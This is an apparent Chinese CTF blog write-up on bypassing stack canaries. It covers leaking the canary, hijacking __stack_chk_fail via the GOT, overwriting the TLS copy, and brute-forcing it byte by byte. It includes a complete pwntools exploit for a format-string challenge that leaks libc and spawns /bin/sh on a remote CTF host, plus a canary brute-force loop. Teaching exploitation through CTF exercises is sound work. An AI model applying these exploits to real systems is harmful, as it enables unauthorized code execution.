+++
date = '2026-12-05T13:55:58+08:00'
draft = false
title = 'Canary处理逻辑'
tags = ["canary"]
categories = ["CTF"]
summary = "Canary 绕过是栈溢出利用中的关键一环：通过泄露、爆破、劫持 __stack_chk_fail、篡改 TLS 中的 canary 值，或利用 canary 末尾 \\x00 的特性，绕过栈保护检查，最终控制返回地址"
+++

## 背景

在19世纪到20世纪早期的煤矿中，矿工们会把活的金丝雀带入地下矿井。因为金丝雀对甲烷、一氧化碳等有毒气体远比人类敏感。一旦矿井中出现危险气体，金丝雀会最先出现不适、停止鸣叫甚至死亡，这就等于向矿工发出了早期预警，让他们能在人类身体受到致命伤害前及时撤离

计算机安全领域借用了这个场景，将栈上的保护值称为 “Stack Canary”，是因为它在程序运行中扮演的角色，与矿坑里的金丝雀几乎完全对应：

- 放置位置：在函数栈帧中，Canary 被安放在局部缓冲区（如字符数组）和保存的返回地址（RBP/RIP）之间

- “有毒气体”：在栈溢出的场景下，攻击者从缓冲区向高地址写入数据，试图覆盖返回地址。这股“恶意数据流”就是 Canary 要检测的“有毒气体”

- “预警死亡”：如果攻击者试图覆盖返回地址，必然会先覆盖到 Canary，导致其值被篡改。函数返回前，程序会检查 Canary 的值是否改变。一旦发现被改，就会立刻触发 __stack_chk_fail，终止程序

所以，Canary 的核心逻辑就是：它“牺牲”自己（值被改写），来警告系统“栈已被污染，不能再继续执行了”，这完美复现了矿坑中金丝雀作为“生物预警系统”的使命

## 绕过方案

### 方案一：泄露栈中的 Canary

Canary 设计为以字节 `\x00` 结尾，本意是为了保证 Canary 可以截断字符串。 泄露栈中的 Canary 的思路是覆盖 Canary 的低字节，来打印出剩余的 Canary 部分。 这种利用方式需要存在合适的输出函数，并且可能需要第一溢出泄露 Canary，之后再次溢出控制执行流程。

### 方案二：劫持__stack_chk_fail 函数

已知 Canary 失败的处理逻辑会进入到 `__stack_chk_failed 函数`，`__stack_chk_failed` 函数是一个普通的延迟绑定函数，可以通过修改 GOT 表劫持这个函数。

#### 例题 —— MYCTF（题名： format？）

##### 基本信息

保护情况：

```c
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
    Debuginfo:  Yes
```

- `main` 里面只给了一次读入的机会，然后存在格式化字符串漏洞。
- 如果没开 `canary` 保护，那就是经典 `ret2libc` 的打法：第一轮泄露 `libc基址` ，然后覆盖返回地址到 `vuln` 再构造 `ROP链` 打穿
- 但这里开了 `canary` ，如果这么打会直接崩溃
- 如果给了 `两次利用fmt` 的机会，我们可以先泄露 `canary` ，再打第二轮
- 但这里只给了一次机会，所以可以尝试把`__stack_chk_failed 函数`的 `got表地址改为vuln` ，这样每次触发 `canary` 保护时就可以直接回到 `vuln` ，从而实现多轮利用

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[264]; // [rsp+0h] [rbp-110h] BYREF
  unsigned __int64 v5; // [rsp+108h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  init();
  puts("-----");
  read(0, buf, 0x110uLL);
  printf(buf);
  return 0;
}
```

##### EXP

这里给出脚本

- 需要注意的是：虽然ROP链的长度碰不到canary，我们仍需要刻意去覆盖破坏canary触发`__stack_chk_failed 函数`，否则就回不来了

```python
from pwn import *

#io = process("./vuln4")
io = remote("nc1.ctfplus.cn", 22840)
context.arch = "amd64"
elf = ELF("./vuln4")
libc = ELF("./libc.so.6")

# ===== stage1 =====
payload1 = fmtstr_payload(6, {elf.got["__stack_chk_fail"]: elf.sym["main"]},write_size="byte")
payload1 = payload1.ljust(0x110,b'a')
io.recvuntil(b"-----\n")
io.send(payload1)
io.recvuntil(b"-----\n")

# ===== stage2 =====
payload2 = b"%7$s\x00\x00\x00\x00" + p64(elf.got.printf)
payload2 = payload2.ljust(0x110,b'a')
io.send(payload2)
printf_addr = u64(io.recv(6).ljust(8,b'\x00'))
log.info(hex(printf_addr))
libc_base = printf_addr - libc.sym.printf
log.info(hex(libc_base))

# ===== stage3 =====
io.recvuntil(b"-----\n")
system = libc.sym.system + libc_base
payload3 = fmtstr_payload(6,{elf.got.printf:system})
payload3 = payload3.ljust(0x110,b'a')
io.send(payload3)

# ===== stage4 =====
io.send(b"/bin/sh\x00")
io.interactive()
```


### 方案三：覆盖 TLS 中储存的 Canary 值

已知 Canary 储存在 TLS 中，在函数返回前会使用这个值进行对比。当溢出尺寸较大时，可以同时覆盖栈上储存的 Canary 和 TLS 储存的 Canary 实现绕过。

### 方案四：one-by-one 爆破 Canary

对于 Canary，虽然每次进程重启后的 Canary 不同 (相比 GS，GS 重启后是相同的)，但是同一个进程中的不同线程的 Canary 是相同的， 并且 通过 fork 函数创建的子进程的 Canary 也是相同的，因为 fork 函数会直接拷贝父进程的内存。我们可以利用这样的特点，彻底逐个字节将 Canary 爆破出来。 在著名的 offset2libc 绕过 linux64bit 的所有保护的文章中，作者就是利用这样的方式爆破得到的 Canary: 这是爆破的 Python 代码:

```python
print "[+] Brute forcing stack canary "  

start = len(p) 
stop = len(p)+8  

while len(p) < stop:
    for i in xrange(0,256):
        res = send2server(p + chr(i))
           
        if res != "":
            p = p + chr(i)         
            #print "\t[+] Byte found 0x%02x" % i
            break       
            
        if i == 255:         
            print "[-] Exploit failed"        
            sys.exit(-1)  
            
canary = p[stop:start-1:-1].encode("hex") 
print "   [+] SSP value is 0x%s" % canary
```
